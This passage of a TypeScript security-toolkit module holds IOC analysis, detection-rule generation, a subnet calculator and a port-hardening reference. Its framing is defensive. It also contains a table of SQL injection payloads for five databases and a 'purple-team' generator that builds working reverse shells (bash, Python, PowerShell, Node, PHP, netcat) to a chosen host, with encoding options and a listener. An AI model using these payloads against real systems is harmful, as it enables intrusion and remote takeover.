  return ioc
    .replace(/^hxxps:\/\//i, "https://")
    .replace(/^hxxp:\/\//i, "http://")
    .replace(/\[\.\]/g, ".")
    .replace(/\(dot\)/gi, ".")
    .replace(/\[@\]/g, "@");
}

const SUSPICIOUS_TLDS = new Set(["zip", "mov", "xyz", "top", "click", "gq", "tk", "ml", "cf", "pw", "ru", "su"]);

function classifyIPv4Scope(ip: string): { scope: string; isPrivate: boolean; isLoopback: boolean } {
  const octets = ip.split(".").map(Number);
  const [a, b] = octets;
  if (a === 127) return { scope: "Loopback (RFC 1122)", isPrivate: true, isLoopback: true };
  if (a === 10 || (a === 172 && b >= 16 && b <= 31) || (a === 192 && b === 168)) {
    return { scope: "Private RFC 1918", isPrivate: true, isLoopback: false };
  }
  if (a === 169 && b === 254) return { scope: "Link-Local / Cloud Metadata (169.254.x.x)", isPrivate: true, isLoopback: false };
  if (a === 192 && b === 0 && octets[2] === 2) return { scope: "TEST-NET-1 Documentation", isPrivate: true, isLoopback: false };
  if (a === 198 && b === 51 && octets[2] === 100) return { scope: "TEST-NET-2 Documentation", isPrivate: true, isLoopback: false };
  if (a === 203 && b === 0 && octets[2] === 113) return { scope: "TEST-NET-3 Documentation", isPrivate: true, isLoopback: false };
  if (a >= 224 && a <= 239) return { scope: "Multicast", isPrivate: true, isLoopback: false };
  return { scope: "Public Routable IPv4", isPrivate: false, isLoopback: false };
}

export function isValidIPv4(ip: string): boolean {
  const parts = ip.split(".");
  if (parts.length !== 4) return false;
  return parts.every((p) => /^(0|[1-9]\d{0,2})$/.test(p) && Number(p) <= 255);
}

function isValidIPv6(ip: string): boolean {
  if (!ip.includes(":")) return false;
  if ((ip.match(/::/g) || []).length > 1) return false;
  const [left, right] = ip.split("::");
  const leftParts = left ? left.split(":") : [];
  const rightParts = right ? right.split(":") : [];
  const allParts = [...leftParts, ...rightParts];
  if (allParts.some((g) => !/^[0-9a-fA-F]{1,4}$/.test(g))) return false;
  if (ip.includes("::")) {
    return allParts.length < 8;
  }
  return allParts.length === 8;
}

export function analyzeIOC(rawInput: string): IOCAnalysis {
  const original = rawInput.trim();
  const normalized = refangIOC(original);
  const defanged = defangIOC(normalized);
  const findings: string[] = [];
  let type: IOCAnalysis["type"] = "unknown";
  let scope = "Unclassified";
  let riskScore = 10;
  let mitreTechniques: IOCAnalysis["mitreTechniques"] = [];
  let ruleFormat = "Sigma";
  let ruleBody = "";

  if (/^CVE-\d{4}-\d{4,}$/i.test(normalized)) {
    type = "cve";
    scope = "Vulnerability Identifier";
    riskScore = 55;
    findings.push("Valid NVD CVE identifier format.");
    findings.push("Cross-check CVSS v3.1/v4.0 score, EPSS exploitation probability, and CISA KEV listing.");
    mitreTechniques = [
      { id: "T1190", name: "Exploit Public-Facing Application", tactic: "Initial Access" },
      { id: "T1203", name: "Exploitation for Client Execution", tactic: "Execution" },
    ];
    ruleFormat = "Sigma (Vuln Watch)";
    ruleBody = `title: Vulnerability Scan Detection - ${normalized.toUpperCase()}\nstatus: experimental\ndetection:\n  selection:\n    cve_id: '${normalized.toUpperCase()}'\n  condition: selection\nlevel: high`;
  } else if (isValidIPv4(normalized)) {
    type = "ipv4";
    const info = classifyIPv4Scope(normalized);
    scope = info.scope;
    riskScore = info.isPrivate ? 15 : 35;
    findings.push(`Valid IPv4 address classified as ${info.scope}.`);
    if (normalized === "169.254.169.254") {
      riskScore = 80;
      findings.push("Cloud instance metadata endpoint — frequent SSRF target.");
    }
    mitreTechniques = [{ id: "T1071", name: "Application Layer Protocol", tactic: "Command and Control" }];
    ruleFormat = "Snort / Suricata";
    ruleBody = `alert ip any any -> ${normalized} any (msg:"IOC Watchlist Hit ${normalized}"; sid:1000001; rev:1;)`;
  } else if (isValidIPv6(normalized)) {
    type = "ipv6";
    scope = normalized.startsWith("fe80") ? "Link-Local IPv6" : normalized === "::1" ? "Loopback IPv6" : "Global IPv6";
    riskScore = 25;
    findings.push(`Valid IPv6 literal (${scope}).`);
    mitreTechniques = [{ id: "T1071", name: "Application Layer Protocol", tactic: "Command and Control" }];
    ruleFormat = "Suricata";
    ruleBody = `alert ip any any -> [${normalized}] any (msg:"IOC IPv6 Hit"; sid:1000002; rev:1;)`;
  } else if (/^\d{1,3}(\.\d{1,3}){3}\/\d{1,2}$/.test(normalized)) {
    type = "cidr";
    scope = "IPv4 Network Block";
    riskScore = 20;
    findings.push("CIDR block detected. Inspect subnet boundaries in the Network Workbench.");
    ruleFormat = "Suricata";
    ruleBody = `alert ip any any -> ${normalized} any (msg:"CIDR Block Match"; sid:1000003; rev:1;)`;
  } else if (/^[a-fA-F0-9]{32}$/.test(normalized)) {
    type = "md5";
    scope = "128-bit File Hash";
    riskScore = 30;
    findings.push("MD5 digest format (note: prefer SHA-256 for collision-resistant threat intel sharing).");
    mitreTechniques = [{ id: "T1027", name: "Obfuscated Files or Information", tactic: "Defense Evasion" }];
    ruleFormat = "YARA";
    ruleBody = `import "hash"\nrule IOC_MD5_Match {\n  condition: hash.md5(0, filesize) == "${normalized.toLowerCase()}"\n}`;
  } else if (/^[a-fA-F0-9]{40}$/.test(normalized)) {
    type = "sha1";
    scope = "160-bit File Hash";
    riskScore = 30;
    findings.push("SHA-1 digest format (deprecated for integrity checks; corroborate with SHA-256).");
    mitreTechniques = [{ id: "T1027", name: "Obfuscated Files or Information", tactic: "Defense Evasion" }];
    ruleFormat = "YARA";
    ruleBody = `import "hash"\nrule IOC_SHA1_Match {\n  condition: hash.sha1(0, filesize) == "${normalized.toLowerCase()}"\n}`;
  } else if (/^[a-fA-F0-9]{64}$/.test(normalized)) {
    type = "sha256";
    scope = "256-bit File Hash";
    riskScore = 30;
    findings.push("SHA-256 digest format — canonical identifier for malware intelligence and EDR blocklists.");
    mitreTechniques = [{ id: "T1204", name: "User Execution", tactic: "Execution" }];
    ruleFormat = "YARA";
    ruleBody = `import "hash"\nrule IOC_SHA256_Match {\n  condition: hash.sha256(0, filesize) == "${normalized.toLowerCase()}"\n}`;
  } else if (/^[a-fA-F0-9]{128}$/.test(normalized)) {
    type = "sha512";
    scope = "512-bit File Hash";
    riskScore = 25;
    findings.push("SHA-512 digest format.");
    ruleFormat = "YARA";
    ruleBody = `// SHA-512 indicator: ${normalized.toLowerCase()}`;
  } else if (/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(normalized)) {
    type = "email";
    const domain = normalized.split("@")[1].toLowerCase();
    const tld = domain.split(".").pop() || "";
    scope = "Email Address";
    riskScore = SUSPICIOUS_TLDS.has(tld) ? 55 : 22;
    findings.push(`Domain extracted: ${domain}.`);
    if (SUSPICIOUS_TLDS.has(tld)) findings.push(`TLD '.${tld}' is frequently abused in phishing campaigns.`);
    mitreTechniques = [{ id: "T1566.001", name: "Spearphishing Attachment", tactic: "Initial Access" }];
    ruleFormat = "Sigma (Email Gateway)";
    ruleBody = `title: Suspicious Sender Watch\ndetection:\n  selection:\n    sender: '${normalized.toLowerCase()}'\n  condition: selection\nlevel: medium`;
  } else if (/^https?:\/\//i.test(normalized)) {
    type = "url";
    scope = "HTTP/HTTPS URL";
    try {
      const parsed = new URL(normalized);
      const host = parsed.hostname.toLowerCase();
      const tld = host.split(".").pop() || "";
      riskScore = 25;
      if (parsed.protocol === "http:") {
        riskScore += 15;
        findings.push("Unencrypted HTTP transport.");
      }
      if (parsed.username || parsed.password) {
        riskScore += 30;
        findings.push("Embedded credentials/userinfo in URL (common phishing obfuscation).");
      }
      if (isValidIPv4(host)) {
        riskScore += 25;
        findings.push("URL points directly to a raw IPv4 address instead of a domain.");
      }
      if (host.startsWith("xn--")) {
        riskScore += 25;
        findings.push("Punycode (IDN) domain detected — inspect for homograph spoofing.");
      }
      if (SUSPICIOUS_TLDS.has(tld)) {
        riskScore += 20;
        findings.push(`Elevated-risk TLD detected (.${tld}).`);
      }
      if (/login|verify|secure|update|account|wallet|auth/i.test(parsed.pathname + parsed.search)) {
        riskScore += 15;
        findings.push("Credential-themed path/query keywords present.");
      }
      mitreTechniques = [
        { id: "T1566.002", name: "Spearphishing Link", tactic: "Initial Access" },
        { id: "T1105", name: "Ingress Tool Transfer", tactic: "Command and Control" },
      ];
      ruleFormat = "Sigma (Proxy)";
      ruleBody = `title: Suspicious URL Request\ndetection:\n  selection:\n    c-uri|contains: '${host}'\n  condition: selection\nlevel: high`;
    } catch {
      findings.push("Malformed URL syntax.");
      riskScore = 40;
    }
  } else if (/^(?:[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,63}$/.test(normalized)) {
    type = "domain";
    const lower = normalized.toLowerCase();
    const tld = lower.split(".").pop() || "";
    scope = "FQDN / Domain";
    riskScore = 20;
    if (lower.includes("xn--")) {
      riskScore += 25;
      findings.push("Punycode label detected — potential homograph attack.");
    }
    if (SUSPICIOUS_TLDS.has(tld)) {
      riskScore += 22;
      findings.push(`TLD '.${tld}' carries elevated abuse prevalence.`);
    }
    if (lower.split(".").length >= 4) {
      riskScore += 12;
      findings.push("Deep subdomain nesting (often seen in DGA or fast-flux infrastructure).");
    }
    findings.push("Use Live DNS Lookup to inspect A, AAAA, MX, TXT, and NS records.");
    mitreTechniques = [{ id: "T1568", name: "Dynamic Resolution", tactic: "Command and Control" }];
    ruleFormat = "Sigma (DNS)";
    ruleBody = `title: DNS Query Watchlist - ${lower}\ndetection:\n  selection:\n    query|endswith: '${lower}'\n  condition: selection\nlevel: medium`;
  } else {
    findings.push("Could not classify input. Supported types: IPv4, IPv6, CIDR, Domain, URL, Email, MD5, SHA-1, SHA-256, SHA-512, CVE.");
  }

  riskScore = Math.min(100, riskScore);
  const riskLevel: IOCAnalysis["riskLevel"] =
    riskScore >= 70 ? "high" : riskScore >= 45 ? "medium" : riskScore >= 25 ? "low" : "info";

  return {
    original,
    normalized,
    defanged,
    type,
    scope,
    riskLevel,
    riskScore,
    findings,
    mitreTechniques,
    detectionRule: {
      format: ruleFormat,
      rule: ruleBody || `// No auto-rule for type "${type}"`,
    },
  };
}

// ---------- IPv4 Subnet / CIDR Calculator ----------

function ipToInt(ip: string): number {
  const parts = ip.split(".").map(Number);
  return (((parts[0] << 24) | (parts[1] << 16) | (parts[2] << 8) | parts[3]) >>> 0);
}

function intToIp(num: number): string {
  return [
    (num >>> 24) & 255,
    (num >>> 16) & 255,
    (num >>> 8) & 255,
    num & 255,
  ].join(".");
}

function intToBinary(num: number): string {
  return [
    ((num >>> 24) & 255).toString(2).padStart(8, "0"),
    ((num >>> 16) & 255).toString(2).padStart(8, "0"),
    ((num >>> 8) & 255).toString(2).padStart(8, "0"),
    (num & 255).toString(2).padStart(8, "0"),
  ].join(".");
}

export function calculateSubnet(input: string): SubnetResult {
  const trimmed = input.trim();
  const segments = trimmed.split("/");
  if (segments.length > 2) {
    throw new Error("Enter a valid IPv4 address or CIDR block (e.g. 192.168.1.0/24)");
  }
  const [ipPart, prefixPart] = segments;
  if (!ipPart || !isValidIPv4(ipPart)) {
    throw new Error("Enter a valid IPv4 address or CIDR block (e.g. 192.168.1.0/24)");
  }
  if (prefixPart !== undefined && !/^\d{1,2}$/.test(prefixPart)) {
    throw new Error("CIDR prefix must be an integer between 0 and 32");
  }
  const prefix = prefixPart === undefined ? 24 : Number(prefixPart);
  if (!Number.isInteger(prefix) || prefix < 0 || prefix > 32) {
    throw new Error("CIDR prefix must be an integer between 0 and 32");
  }

  const ipInt = ipToInt(ipPart);
  const maskInt = prefix === 0 ? 0 : ((0xffffffff << (32 - prefix)) >>> 0);
  const wildcardInt = (~maskInt) >>> 0;
  const networkInt = (ipInt & maskInt) >>> 0;
  const broadcastInt = (networkInt | wildcardInt) >>> 0;
  const totalAddresses = Math.pow(2, 32 - prefix);

  let usableHosts = totalAddresses - 2;
  let firstHostInt = (networkInt + 1) >>> 0;
  let lastHostInt = (broadcastInt - 1) >>> 0;

  if (prefix === 32) {
    usableHosts = 1;
    firstHostInt = networkInt;
    lastHostInt = networkInt;
  } else if (prefix === 31) {
    usableHosts = 2; // RFC 3021 point-to-point
    firstHostInt = networkInt;
    lastHostInt = broadcastInt;
  }

  const firstOctet = (networkInt >>> 24) & 255;
  const ipClass =
    firstOctet <= 127
      ? "A"
      : firstOctet <= 191
      ? "B"
      : firstOctet <= 223
      ? "C"
      : firstOctet <= 239
      ? "D (Multicast)"
      : "E (Reserved)";

  return {
    input: `${ipPart}/${prefix}`,
    networkAddress: intToIp(networkInt),
    broadcastAddress: intToIp(broadcastInt),
    subnetMask: intToIp(maskInt),
    wildcardMask: intToIp(wildcardInt),
    prefix,
    firstHost: intToIp(firstHostInt),
    lastHost: intToIp(lastHostInt),
    totalAddresses,
    usableHosts,
    ipClass,
    scope: classifyIPv4Scope(intToIp(networkInt)).scope,
    binaryMask: intToBinary(maskInt),
    binaryNetwork: intToBinary(networkInt),
  };
}

// ---------- Port & Service Knowledge Base ----------

export const PORT_DATABASE: PortInfo[] = [
  { port: 21, service: "FTP", protocol: "TCP", risk: "high", summary: "Cleartext file transfer protocol.", hardening: "Replace with SFTP (22) or FTPS; disable anonymous login." },
  { port: 22, service: "SSH", protocol: "TCP", risk: "medium", summary: "Encrypted remote administration shell.", hardening: "Enforce key-only auth, disable root login, add rate-limiting." },
  { port: 23, service: "Telnet", protocol: "TCP", risk: "critical", summary: "Unencrypted legacy remote shell.", hardening: "Disable immediately and migrate to SSH." },
  { port: 25, service: "SMTP", protocol: "TCP", risk: "medium", summary: "Mail transfer relay.", hardening: "Require STARTTLS, SPF/DKIM/DMARC, prevent open relay." },
  { port: 53, service: "DNS", protocol: "TCP/UDP", risk: "medium", summary: "Domain Name System resolver/authoritative server.", hardening: "Restrict AXFR zone transfers; disable open recursion." },
  { port: 80, service: "HTTP", protocol: "TCP", risk: "medium", summary: "Unencrypted web traffic.", hardening: "Redirect permanently to HTTPS with HSTS." },
  { port: 110, service: "POP3", protocol: "TCP", risk: "high", summary: "Cleartext mail retrieval.", hardening: "Use POP3S (995) with TLS 1.3." },
  { port: 135, service: "MSRPC", protocol: "TCP", risk: "high", summary: "Windows RPC endpoint mapper.", hardening: "Block from untrusted networks at perimeter firewall." },
  { port: 139, service: "NetBIOS", protocol: "TCP", risk: "high", summary: "Legacy Windows session service.", hardening: "Disable NetBIOS over TCP/IP where unused." },
  { port: 143, service: "IMAP", protocol: "TCP", risk: "medium", summary: "Mail access protocol.", hardening: "Enforce IMAPS (993) with modern ciphers." },
  { port: 389, service: "LDAP", protocol: "TCP/UDP", risk: "high", summary: "Directory queries (cleartext bind risk).", hardening: "Migrate to LDAPS (636) with channel binding." },
  { port: 443, service: "HTTPS", protocol: "TCP", risk: "low", summary: "TLS-encrypted web application traffic.", hardening: "Enforce TLS 1.2/1.3, security headers, and WAF rules." },
  { port: 445, service: "SMB", protocol: "TCP", risk: "critical", summary: "Windows file sharing (frequent worm/ransomware vector).", hardening: "Never expose to internet; disable SMBv1 and enforce signing." },
  { port: 1433, service: "MSSQL", protocol: "TCP", risk: "high", summary: "Microsoft SQL Server database.", hardening: "Keep on private VLAN; enforce least privilege and MFA bastion." },
  { port: 1521, service: "Oracle DB", protocol: "TCP", risk: "high", summary: "Oracle TNS listener.", hardening: "Restrict to app subnets and enable TLS TCPS." },
  { port: 2375, service: "Docker API", protocol: "TCP", risk: "critical", summary: "Unauthenticated Docker daemon socket.", hardening: "Disable TCP exposure; use mutual TLS on 2376 or Unix socket." },
  { port: 3000, service: "Node / Dev Web", protocol: "TCP", risk: "low", summary: "Common web development server port.", hardening: "Place behind reverse proxy with TLS in production." },
  { port: 3306, service: "MySQL", protocol: "TCP", risk: "high", summary: "MySQL / MariaDB server.", hardening: "Bind to localhost or private subnet; disallow remote root." },
  { port: 3389, service: "RDP", protocol: "TCP/UDP", risk: "critical", summary: "Remote Desktop Protocol (high brute-force target).", hardening: "Require VPN/ZTNA gateway + NLA + MFA." },
  { port: 5432, service: "PostgreSQL", protocol: "TCP", risk: "high", summary: "PostgreSQL relational database.", hardening: "Restrict pg_hba.conf with scram-sha-256 and TLS." },
  { port: 5900, service: "VNC", protocol: "TCP", risk: "high", summary: "Remote framebuffer GUI access.", hardening: "Tunnel strictly over SSH/VPN." },
  { port: 6379, service: "Redis", protocol: "TCP", risk: "critical", summary: "In-memory store (often unauthenticated by default).", hardening: "Require ACL password, bind loopback, disable dangerous commands." },
  { port: 6443, service: "Kubernetes API", protocol: "TCP", risk: "high", summary: "Cluster control-plane API server.", hardening: "Enforce RBAC, disable anonymous auth, restrict source CIDRs." },
  { port: 8080, service: "HTTP Alt", protocol: "TCP", risk: "medium", summary: "Alternate web/proxy/admin server.", hardening: "Authenticate admin consoles and proxy through TLS." },
  { port: 8443, service: "HTTPS Alt", protocol: "TCP", risk: "low", summary: "Alternate TLS web/management endpoint.", hardening: "Keep software patched and enforce strong TLS suites." },
  { port: 9200, service: "Elasticsearch", protocol: "TCP", risk: "critical", summary: "Search/index HTTP API (data exposure risk).", hardening: "Enable X-Pack security/TLS and keep off public internet." },
  { port: 27017, service: "MongoDB", protocol: "TCP", risk: "critical", summary: "Document database listener.", hardening: "Enable SCRAM auth, bind private IP, enforce TLS." },
];

export function lookupPortsInRange(startPort: number, endPort: number): PortInfo[] {
  const start = Math.max(1, Math.min(65535, Math.floor(startPort)));
  const end = Math.max(start, Math.min(65535, Math.floor(endPort)));
  return PORT_DATABASE.filter((p) => p.port >= start && p.port <= end);
}

export function buildNmapCommand(options: {
  target: string;
  ports: string;
  scanType: "syn" | "connect" | "version" | "vuln";
  timing: "T2" | "T3" | "T4";
  noPing: boolean;
}): string {
  const flags: string[] = ["nmap"];
  if (options.scanType === "syn") flags.push("-sS");
  else if (options.scanType === "connect") flags.push("-sT");
  else if (options.scanType === "version") flags.push("-sV -sC");
  else flags.push("-sV --script vuln");

  flags.push(`-${options.timing}`);
  if (options.noPing) flags.push("-Pn");
  if (options.ports.trim()) flags.push(`-p ${options.ports.trim().replace(/\s+/g, "")}`);
  flags.push(options.target.trim() || "192.168.1.0/24");
  return flags.join(" ");
}

// ---------- SQLi Reference & Remediation ----------

export type SQLiDbType = "mysql" | "postgresql" | "mssql" | "oracle" | "sqlite";
export type SQLiAttackType =
  | "union-based"
  | "boolean-based"
  | "time-based"
  | "error-based"
  | "auth-bypass"
  | "schema-enum";

export interface SQLiReference {
  payload: string;
  explanation: string;
  remediation: {
    node: string;
    python: string;
    go: string;
    java: string;
  };
}

const SQLI_PAYLOADS: Record<SQLiDbType, Record<SQLiAttackType, { payload: string; explanation: string }>> = {
  mysql: {
    "union-based": {
      payload: "' UNION SELECT 1,2,3,user(),database(),version()-- ",
      explanation: "Appends a UNION query matching column count to inspect database metadata.",
    },
    "boolean-based": {
      payload: "' AND 1=1-- ",
      explanation: "Tests blind boolean response differences between TRUE and FALSE predicates.",
    },
    "time-based": {
      payload: "' AND SLEEP(5)-- ",
      explanation: "Induces a measurable 5-second delay when query output is suppressed.",
    },
    "error-based": {
      payload: "' AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- ",
      explanation: "Triggers an XPath error message leaking version metadata in verbose configs.",
    },
    "auth-bypass": {
      payload: "' OR 1=1-- ",
      explanation: "Forces a login WHERE predicate to evaluate true when input is concatenated.",
    },
    "schema-enum": {
      payload: "' UNION SELECT table_name,column_name FROM information_schema.columns WHERE table_schema=database()-- ",
      explanation: "Reads table and column names from MySQL information_schema.",
    },
  },
  postgresql: {
    "union-based": {
      payload: "' UNION SELECT 1,2,current_user,current_database(),version()-- ",
      explanation: "Extracts active role, database name, and engine version via UNION.",
    },
    "boolean-based": {
      payload: "' AND (SELECT 'a')='a'-- ",
      explanation: "Verifies blind conditional evaluation against PostgreSQL syntax.",
    },
    "time-based": {
      payload: "' AND pg_sleep(5)-- ",
      explanation: "Calls pg_sleep to measure server-side execution delay.",
    },
    "error-based": {
      payload: "' AND CAST(version() AS INT)=1-- ",
      explanation: "Causes an intentional type-cast error exposing the version string.",
    },
    "auth-bypass": {
      payload: "admin'-- ",
      explanation: "Comments out subsequent password verification clause in unsafe queries.",
    },
    "schema-enum": {
      payload: "' UNION SELECT table_name,column_name FROM information_schema.columns WHERE table_schema='public'-- ",
      explanation: "Enumerates public schema tables and columns.",
    },
  },
  mssql: {
    "union-based": {
      payload: "' UNION SELECT 1,USER_NAME(),DB_NAME(),@@version-- ",
      explanation: "Queries identity, database, and build version using T-SQL.",
    },
    "boolean-based": {
      payload: "' AND 1=1-- ",
      explanation: "Blind boolean check for T-SQL WHERE clauses.",
    },
    "time-based": {
      payload: "'; WAITFOR DELAY '00:00:05'-- ",
      explanation: "Uses T-SQL WAITFOR DELAY for blind timing validation.",
    },
    "error-based": {
      payload: "' AND 1=CONVERT(INT,@@version)-- ",
      explanation: "Forces conversion error exposing SQL Server version.",
    },
    "auth-bypass": {
      payload: "' OR '1'='1'-- ",
      explanation: "Classic tautology bypassing concatenated credential checks.",
    },
    "schema-enum": {
      payload: "' UNION SELECT name,NULL FROM sysobjects WHERE xtype='U'-- ",
      explanation: "Lists user-defined table names from sysobjects.",
    },
  },
  oracle: {
    "union-based": {
      payload: "' UNION SELECT user,banner FROM v$version-- ",
      explanation: "Oracle requires FROM DUAL/table in UNION SELECT statements.",
    },
    "boolean-based": {
      payload: "' AND (SELECT 'x' FROM dual)='x'-- ",
      explanation: "Tests boolean truth evaluation using Oracle's DUAL table.",
    },
    "time-based": {
      payload: "' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1-- ",
      explanation: "Introduces a 5-second delay without requiring privileged DBMS_LOCK.",
    },
    "error-based": {
      payload: "' AND CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE rownum=1))=1-- ",
      explanation: "Forces an Oracle text error exposing the banner version.",
    },
    "auth-bypass": {
      payload: "' OR 1=1-- ",
      explanation: "Tautology test for unparameterized Oracle login queries.",
    },
    "schema-enum": {
      payload: "' UNION SELECT table_name,owner FROM all_tables WHERE rownum<=20-- ",
      explanation: "Enumerates accessible tables via ALL_TABLES data dictionary.",
    },
  },
  sqlite: {
    "union-based": {
      payload: "' UNION SELECT 1,sqlite_version(),NULL-- ",
      explanation: "Retrieves SQLite engine version via UNION.",
    },
    "boolean-based": {
      payload: "' AND 1=1-- ",
      explanation: "Checks blind boolean logic in SQLite WHERE clauses.",
    },
    "time-based": {
      payload: "' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(10000000))))-- ",
      explanation: "Heavy CPU expression used for blind timing tests (no native sleep).",
    },
    "error-based": {
      payload: "' AND 1=CAST(sqlite_version() AS INT)-- ",
      explanation: "Tests type conversion behavior on SQLite.",
    },
    "auth-bypass": {
      payload: "' OR 1=1-- ",
      explanation: "Forces true evaluation in concatenated SQLite authentication queries.",
    },
    "schema-enum": {
      payload: "' UNION SELECT name,sql FROM sqlite_master WHERE type='table'-- ",
      explanation: "Reads table definitions from sqlite_master catalog.",
    },
  },
};

export function getSQLiReference(dbType: SQLiDbType, attackType: SQLiAttackType): SQLiReference {
  const entry = SQLI_PAYLOADS[dbType][attackType];
  return {
    payload: entry.payload,
    explanation: entry.explanation,
    remediation: {
      node: `// Parameterized query (Node.js pg / mysql2)\nconst { rows } = await db.query(\n  "SELECT id, email, role FROM users WHERE username = $1",\n  [username]\n);`,
      python: `# Parameterized query (Python psycopg / sqlite3)\ncursor.execute(\n    "SELECT id, email, role FROM users WHERE username = %s",\n    (username,)\n)`,
      go: `// Parameterized query (Go database/sql)\nrow := db.QueryRow(\n    "SELECT id, email, role FROM users WHERE username = $1",\n    username,\n)`,
      java: `// Parameterized query (Java PreparedStatement)\ntry (PreparedStatement ps = conn.prepareStatement(\n    "SELECT id, email, role FROM users WHERE username = ?")) {\n    ps.setString(1, username);\n    try (ResultSet rs = ps.executeQuery()) { /* ... */ }\n}`,
    },
  };
}

// ---------- Purple-Team Payload & Detection Workbench ----------

export function generateAuthorizedPayload(options: {
  template: "bash-tcp" | "python-pty" | "powershell-tcp" | "node-tcp" | "php-sock" | "nc-mkfifo";
  host: string;
  port: string;
  encoding: "none" | "base64" | "url" | "double-url" | "hex" | "ps-utf16le";
}): { raw: string; encoded: string; listener: string; detectionRule: string } {
  const host = options.host.trim() || "10.10.14.2";
  const port = /^\d+$/.test(options.port.trim()) ? options.port.trim() : "4444";

  let raw = "";
  let detectionRule = "";
  switch (options.template) {
    case "bash-tcp":
      raw = `bash -i >& /dev/tcp/${host}/${port} 0>&1`;
      detectionRule = `title: Bash TCP Interactive Redirect\ndetection:\n  selection:\n    CommandLine|contains|all:\n      - '/dev/tcp/'\n      - '>&'\n  condition: selection\nlevel: high`;
      break;
    case "python-pty":
      raw = `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("${host}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/sh")'`;
      detectionRule = `title: Python Socket PTY Spawn\ndetection:\n  selection:\n    CommandLine|contains|all:\n      - 'socket.connect'\n      - 'pty.spawn'\n  condition: selection\nlevel: high`;
      break;
    case "powershell-tcp":
      raw = `$c=New-Object Net.Sockets.TCPClient('${host}',${port});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()`;
      detectionRule = `title: PowerShell TCPClient IEX Loop\ndetection:\n  selection:\n    ScriptBlockText|contains|all:\n      - 'Net.Sockets.TCPClient'\n      - 'GetStream'\n      - 'iex'\n  condition: selection\nlevel: critical`;
      break;
    case "node-tcp":
      raw = `node -e "const n=require('net'),c=require('child_process');const s=n.connect(${port},'${host}',()=>{const p=c.spawn('/bin/sh',[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});"`;
      detectionRule = `title: Node.js Reverse Socket Pipe\ndetection:\n  selection:\n    CommandLine|contains|all:\n      - 'child_process'\n      - 'net'\n      - '.pipe('\n  condition: selection\nlevel: high`;
      break;
    case "php-sock":
      raw = `php -r '$s=fsockopen("${host}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`;
      detectionRule = `title: PHP fsockopen Shell Spawn\ndetection:\n  selection:\n    CommandLine|contains|all:\n      - 'fsockopen'\n      - 'exec('\n  condition: selection\nlevel: high`;
      break;
    case "nc-mkfifo":
      raw = `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${host} ${port} >/tmp/f`;
      detectionRule = `title: Netcat Named Pipe Redirect\ndetection:\n  selection:\n    CommandLine|contains|all:\n      - 'mkfifo'\n      - 'nc '\n  condition: selection\nlevel: high`;
      break;
  }

  let encoded = raw;
  if (options.encoding !== "none") {
    encoded = transformEncoding(raw, options.encoding, "encode");
  }

  return {
    raw,
    encoded,
    listener: `rlwrap nc -lvnp ${port}`,
    detectionRule,
  };
}

// ---------- Formatting Helpers ----------

export function csvEscape(value: string): string {
  // Neutralize spreadsheet formula injection when exported logs/IOCs start with control chars
  const neutralized = /^[=+\-@\t\r]/.test(value) ? `'${value}` : value;
  const safe = neutralized.replace(/"/g, '""');
  return `"${safe}"`;
}

export function formatBytes(bytes: number): string {
  if (bytes < 1024) return `${bytes} B`;
  if (bytes < 1024 * 1024) return `${(bytes / 1024).toFixed(1)} KB`;
  return `${(bytes / (1024 * 1024)).toFixed(2)} MB`;
}

export function formatDate(dateString: string): string {
  const parsed = new Date(dateString);
  if (Number.isNaN(parsed.getTime())) return dateString;
  return parsed.toLocaleDateString("en-US", {
    year: "numeric",
    month: "short",
    day: "numeric",
  });
}
